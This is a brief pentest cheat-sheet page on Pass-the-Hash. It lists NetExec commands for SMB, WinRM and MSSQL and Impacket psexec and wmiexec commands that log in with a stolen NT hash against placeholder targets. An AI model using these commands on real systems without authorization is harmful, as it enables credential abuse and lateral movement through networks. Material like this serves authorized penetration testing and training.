# Pass-the-Hash

Back to [Lateral Movement](README.md) | Related: [SMB](../services/smb.md) | [WinRM](../services/winrm.md) | [MSSQL](../services/mssql.md)

Pass-the-Hash authenticates with an NT hash instead of the cleartext password.

## NetExec

```bash
# SMB
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'

# Local account
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>' --local-auth

# WinRM
nxc winrm <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'

# MSSQL
nxc mssql <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
```

## Impacket

```bash
impacket-psexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'
impacket-wmiexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'
```

A successful hash login only proves the credential works. Enumerate the access level before executing commands.
